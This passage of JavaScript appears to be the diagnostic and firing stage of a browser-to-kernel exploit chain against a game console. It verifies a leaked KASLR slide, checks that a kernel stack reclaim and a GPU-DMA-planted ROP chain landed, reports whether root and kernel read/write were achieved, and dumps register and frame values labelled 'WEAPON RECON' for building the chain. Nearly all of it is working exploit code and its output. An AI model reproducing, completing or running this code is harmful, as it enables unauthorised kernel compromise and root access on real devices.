          beacon('PIPECHK', 'real pipe rfd=' + _rfd + ' (stored->ps5rfd) | this load used PIPEFD=' + Number(PIPEFD) + ', next load park select(' + _rfd + ') + wake write(' + (_rfd + 1) + ') => ' + (_rfd === Number(PIPEFD) ? 'ALREADY MATCHED' : 'was MISMATCH, now corrected for next fire'));
          flush_beacons();
        } catch (e) {}
      } else {
        // FIRE pass: host injected SLIDE. If the live frame disagrees, the injection is STALE (console rebooted).
        if (frameOK && rtSlide !== SLIDE) {
          beacon('SELFHEAL', 'WARN injected slide=0x' + SLIDE.toString(16) + ' != live=0x' + rtSlide.toString(16) + ' (STALE: re-leak before firing)'); flush_beacons();
        }
        beacon('TERMCHK', 'SURVIVED poc_main (clean-resume)|cap62=' + CAP62_ON + '|slide=0x' + SLIDE.toString(16) + '|S=' + qq(0x34b8) + '|S+0x30=' + qq(0x34e8) + ' (reclaimOK if S=..' + ((0x80e32b24n + SLIDE) & 0xffffffffn).toString(16) + '; chain landed if S+0x30=..' + ((G_LEARAX + SLIDE) & 0xffffffffn).toString(16) + '=G_LEARAX)'); flush_beacons();
        // EXACT reclaim gate vs the INDEPENDENT F12 slide (SLIDE=K): absolute-RA match, NOT the self-referential
        // delta. A partial/stale/non-wakeable reclaim fails [S]==0x80e32b24+K => attributes HIT (clean live frame,
        // BODY will run) vs MISS. In NOWAKE dry-run this measures the per-load reclaim hit-rate with zero fire risk.
        {
          const wantS = (0xffffffff80e32b24n + SLIDE) & 0xffffffffffffffffn;
          const wantPL = (G_LEARAX + SLIDE) & 0xffffffffffffffffn;     // ENTRY[0] = G_LEARAX (pivot)
          const wantBody = (BODY0 + SLIDE) & 0xffffffffffffffffn;      // BODY[0] (variant-specific; AltDisposal#1 => 0x80e4710c)
          const reclaimOK = bb(0x34b8) === wantS;
          const entryOK = bb(0x34e8) === wantPL, bodyOK = bb(0x30b8) === wantBody;
          const sent = qq(0x34f8);   // [S+0x40]: 0xC0DE if the re-park BODY ran on a clean hit (survive+sentinel => re-park OK)
          beacon('HITGATE', (reclaimOK && entryOK && bodyOK ? 'HIT' : 'MISS')
            + '|reclaim=' + (reclaimOK ? 'OK' : 'MISS') + '|entry=' + (entryOK ? 'OK' : 'miss') + '|body=' + (bodyOK ? 'OK' : 'miss')
            + '|SENT=' + sent + (sent === '000000000000c0de' ? '(BODY RAN)' : '')
            + '|S=' + qq(0x34b8) + '(want' + (wantS & 0xffffffffn).toString(16) + ')|ENTRY=' + qq(0x34e8) + '|BODY=' + qq(0x30b8) + '(want' + (wantBody & 0xffffffffn).toString(16) + ')'
            + (NOWAKE ? ' [DRYRUN]' : '')); flush_beacons();
        }
      }
    }
    if (TERMTEST && DOFIRE) {
      const before = u32(read32(Number(DIAG) + 0x810));  // baseline getuid (pre-fire sandbox uid)
      const after = u32(read32(Number(DIAG) + 0x808));   // post-fire getuid (cr_ruid; 0 == root)
      const cap = u32(read32(Number(DIAG) + 0x818));     // post-fire cap62 oracle (22=set/BODY ran, 1=clear/miss)
      // CORRECT legend (Cap62GetuidReconcile): sc636 is a cap62-GATED syscall. cap=0 => cap62 SET (gate passed);
      // cap=0xffffffff(-1) => cap62 CLEAR (EPERM); cap=0x22222222 => BATCH2 skipped (sentinel intact = MISS, NOT root).
      // getuid after: 0 => root(cr_ruid=0); 0x11111111 => BATCH2 skipped; else => sandbox uid (not root).
      const ran = (after !== 0x11111111) && (cap !== 0x22222222);   // BATCH2 actually executed (sentinels overwritten)
      const verdict = !ran ? 'FIRE SKIPPED (gate=MISS or WBUF/BODY-NOT-LANDED, sentinels intact) — NOT root' : (after === 0 && cap === 0 ? 'ROOT ACHIEVED (cr_uid/ruid=0 + cap62 SET) — KERNEL R/W + ROOT' : (after === 0 ? 'getuid=0 but cap62 EPERM(' + cap + ') — uid write landed, cap62 did NOT' : (cap === 0 ? 'cap62 SET but getuid!=0 — cap landed, uid write did NOT' : 'ran but neither landed (cap=' + cap + ') — body no-op')));
      beacon('ROOT', 'getuid before=' + before + ' after=' + after + ' cap62(sc636)=' + cap + ' => ' + verdict); flush_beacons();
    }
    if (NOWAKE && DOFIRE) {
      // PLANT VERIFY (NOWAKE dry-run, DOFIRE only; a leak plants nothing): read back BODY[0]@[C] (DST 0x30b8).
      // BODY[0] must = G_LEARAX+slide if the GPU-DMA CMDW2 plant to [C] landed. MISS => the pivot would ret into garbage.
      const want = ((BODY0 + SLIDE) & 0xffffffffffffffffn).toString(16);
      const qp = (o) => { const lo = u32(read32(d + o)); const hi = u32(read32(d + o + 4)); return hi.toString(16).padStart(8, '0') + lo.toString(16).padStart(8, '0'); };
      const e0 = qp(0x34e8), b0 = qp(0x30b8), b1 = qp(0x30c0), b2 = qp(0x30c8);
      const bOK = b0 === want;
      beacon('PLANTCHK', 'ENTRY[0]@S+0x30=' + e0 + ' | BODY[0]@C=' + b0 + ' BODY[1]@C+8=' + b1 + ' BODY[2]@C+0x10=' + b2 + ' | want(G_LEARAX+slide)=' + want + ' => BODY_' + (bOK ? 'LANDED (CMDW2 GPU-write reliable)' : 'MISS (CMDW2 plant failed => pivot rets into garbage = the crash)')); flush_beacons();
    }
    let hits = [], dumps = [], nz = 0, pat = 0, qat = 0, pages_pat = 0, pages_nz = 0, pages_qat = 0, text = 0, data = 0;
    for (let pg = 0; pg < DMALEN; pg += 0x1000) {
      let ppat = 0, pnz = 0, pqat = 0;
      for (let o = pg; o < pg + 0x1000; o += 8) {
        let lo, hi;
        try { lo = u32(read32(d + o)); hi = u32(read32(d + o + 4)); } catch (e) { continue; }
        if (lo || hi) { nz++; pnz++; }
        if (lo === 0x41414141 && hi === 0x41414141) { pat++; ppat++; }
        if (lo === 0x42424242 && hi === 0x42424242) { qat++; pqat++; }
        if (hi === 0xffffffff && (lo >>> 28) >= 0x8) {
          // .text: 0xffffffff80200000..0x81f00000 (saved kernel return addrs = KASLR). data: >=0x82000000 (ucred/heap).
          const isText = (lo >>> 0) >= 0x00200000 && (lo >>> 0) < 0x02000000;
          if (isText) text++; else data++;
          if (hits.length < 24) hits.push((isText ? 'T' : 'D') + 'pg' + (pg >> 12) + '+0x' + (o - pg).toString(16) + '=ffffffff' + lo.toString(16).padStart(8, '0'));
        }
        // map any pointer-like qword (kernel ffffffff8, module 0x08-0x0b, stage 0x10): first 28, with offset
        if (dumps.length < 28 && (hi === 0xffffffff || (hi >= 0x8 && hi <= 0xb) || hi === 0x10)) {
          dumps.push('pg' + (pg >> 12) + '+0x' + (o - pg).toString(16) + '=' + hi.toString(16) + lo.toString(16).padStart(8, '0'));
        }
      }
      if (ppat > 0) pages_pat++;
      if (pqat > 0) pages_qat++;
      if (pnz > ppat + pqat) pages_nz++;
    }
    const total_pages = DMALEN >> 12;
    const pages_zero = total_pages - pages_pat - pages_nz - pages_qat;
    let ofd = 0; try { ofd = read32(Number(DIAG)); } catch (e) {}
    let thr_lo = 0, thr_hi = 0; try { thr_lo = u32(read32(Number(DIAG2))); thr_hi = u32(read32(Number(DIAG2) + 4)); } catch (e) {}
    // Phase 4a: did the GPU-DMA-WRITE land? read DST at WOFF, compare to WSENT (cafebabe deadbeef)
    let wlo = 0, whi = 0; try { wlo = u32(read32(d + Number(WOFF))); whi = u32(read32(d + Number(WOFF) + 4)); } catch (e) {}
    const wrote = (wlo === 0xdeadbeef && whi === 0xcafebabe);
    beacon('GKPTR_WRITE', 'off=0x' + WOFF.toString(16) + '|val=' + whi.toString(16) + wlo.toString(16).padStart(8, '0') + '|DMA_WRITE_' + (wrote ? 'LANDED' : 'MISS'));
    beacon('GKPTR_THR', 'thr_new_rc=0x' + thr_hi.toString(16) + thr_lo.toString(16).padStart(8, '0'));
    beacon('GKPTR_DIAG', 'open_fd=0x' + u32(ofd).toString(16) + '|pages_pat=' + pages_pat + '|pages_qat=' + pages_qat + '|pages_zero=' + pages_zero + '|pages_other=' + pages_nz);
    beacon('GKPTR', 'nz=' + nz + '|pat=' + pat + '|qat=' + qat + '|kptrs=' + hits.length + (wrote ? '|WRITE_OK' : '') + (hits.length ? '|' + hits.join(',') : ''));
    if (dumps.length) beacon('GKPTR_MAP', dumps.join(','));
    if (hits.length > 0) {
      beacon('GKPTR_VERDICT', 'KSTACK_RECLAIM_OK text(KASLR)=' + text + ' data(ucred)=' + data + ' => kernel read + KASLR CONFIRMED');
      // WEAPON RECON (read-only): dump the S-region qwords needed to build the ROP chain, and recover
      // the kstack KERNEL address from the rbp self-pointer. S in DST = page3(0x3000)+0x4b8 = 0x34b8.
      try {
        const q = (o) => { const lo = u32(read32(d + o)); const hi = u32(read32(d + o + 4)); return hi.toString(16).padStart(8, '0') + lo.toString(16).padStart(8, '0'); };
        const b = (o) => BigInt('0x' + q(o));   // robust: build BigInt from the hex string (JSC BigInt(read32) is flaky)
        const rbp = b(0x34e0);
        const sKern = (rbp & ~0xfffn) | 0x4b8n, cKern = sKern - 0x400n;
        beacon('WEAPON', 'S@0x34b8=' + q(0x34b8) + '|rbx=' + q(0x34c0) + '|r14=' + q(0x34d0) + '|TD=' + q(0x34d8) + '|rbp=' + q(0x34e0) + '|sleepqRA=' + q(0x34e8) + '|SP50=' + q(0x3508) + '|SP78=' + q(0x3530) + '|SP80=' + q(0x3538) + '(SP80 want 0x80e4710c+slide=' + ((0x80e4710cn + SLIDE) & 0xffffffffn).toString(16) + ')');
        // FRAME VERIFY (resume-fix model): [S+0x58..0x70] must be the catch_signals saved r12/r13/r14/r15
        // (kernel ptrs). r13=SP60 is deref'd by the select caller; SP80 must be 0x80e4710c+slide.
        beacon('FRAME', 'SP58(r12)=' + q(0x3510) + '|SP60(r13)=' + q(0x3518) + '|SP68(r14)=' + q(0x3520) + '|SP70(r15)=' + q(0x3528) + '|SP80(RA)=' + q(0x3538) + '|want_RA=..' + ((0x80e4710cn + SLIDE) & 0xffffffffn).toString(16));
        // §7 CALLERPATH: [S+0xA0]=caller RA of sleepq_wait_sig => which park path owns this frame (decides §6.1).
        // _cv_wait_sig(0x8094c6a2+slide): [S+0x60]=curthread (OK). _sleep(0x80e1e1fc+slide): [S+0x60]=priority int (the panic).
        // §6.1 fix now sources TD from [S+0x08] so BOTH paths are safe; this beacon just confirms which we got.
        // Also [S+0x88/0x90/0x98] = ENTRY-overrun witnesses (must equal pre-plant image => ENTRY wrote exactly 0x10 bytes).
        try {
          const sA0 = q(0x3558);
          const cvW = ((0x8094c6a2n + SLIDE) & 0xffffffffn).toString(16).padStart(8, '0');
          const slP = ((0x80e1e1fcn + SLIDE) & 0xffffffffn).toString(16).padStart(8, '0');
          const lo = sA0.slice(-8);
          const path = lo === cvW ? '_cv_wait_sig (TD=curthread; frame clean)' : (lo === slP ? '_sleep (TD=priority int; §6.1 was the panic, now fixed via [S+0x08])' : 'UNKNOWN caller');
          beacon('CALLERPATH', 'S+0xA0(caller RA)=' + sA0 + ' => ' + path + ' | want_cvW=..' + cvW + ' want_sleep=..' + slP + ' || ENTRY-overrun S+0x88=' + q(0x3540) + ' S+0x90=' + q(0x3548) + ' S+0x98=' + q(0x3550));
        } catch (e) { beacon('CALLERPATH', 'err ' + String((e && e.message) || e).slice(0, 60)); }
        beacon('WEAPON2', 'S_kern=' + sKern.toString(16) + '|C_kern=' + cKern.toString(16) + '|C_content(0x30b8..)=' + q(0x30b8) + ',' + q(0x30c0) + ',' + q(0x30c8));
      } catch (e) { beacon('WEAPON', 'err ' + String((e && e.message) || e).slice(0, 60)); }
    } else if (pages_qat > 0) {
      beacon('GKPTR_VERDICT', 'QAT_CONTROL_PASS (' + pages_qat + '/' + total_pages + ' pages reclaimed by userland anon = page IS reachable; kernel-obj failures = container confinement)');
    } else if (pages_nz > 0) {
      beacon('GKPTR_VERDICT', 'RECLAIMED_NONPTR (' + pages_nz + ' pages reclaimed w/ non-ptr data)');
    } else if (pages_zero > 0) {
      beacon('GKPTR_VERDICT', 'RECLAIMED_ZERO (' + pages_zero + '/' + total_pages + ' PAT pages zeroed)');
    } else if (pat > 0) {
      beacon('GKPTR_VERDICT', 'QAT_CONTROL_FAIL (PAT on all ' + pages_pat + ' pages; even userland anon did not reclaim -> structure/addr issue)');
    } else {
      beacon('GKPTR_VERDICT', 'ZERO (GPU read failed or all pages gone)');
    }
    // Deliver research beacons NOW, before any risky trailing call: an extra native_call here costs
    // +2 font triggers and crosses the ~3-trigger leak ceiling => WebProcess OOM before the flush.
    flush_beacons();
    // No per-load thread cleanup: the parked reclaim threads die with the WebProcess at load end (one-shot
    // load, no cross-load accumulation). The fire path wakes them in BATCH2 (poc_run2), so no separate wake here.
  } catch (e) {
    beacon('GKPTR_ERR', String((e && e.message) || e).slice(0, 140));
    flush_beacons();
  }
}
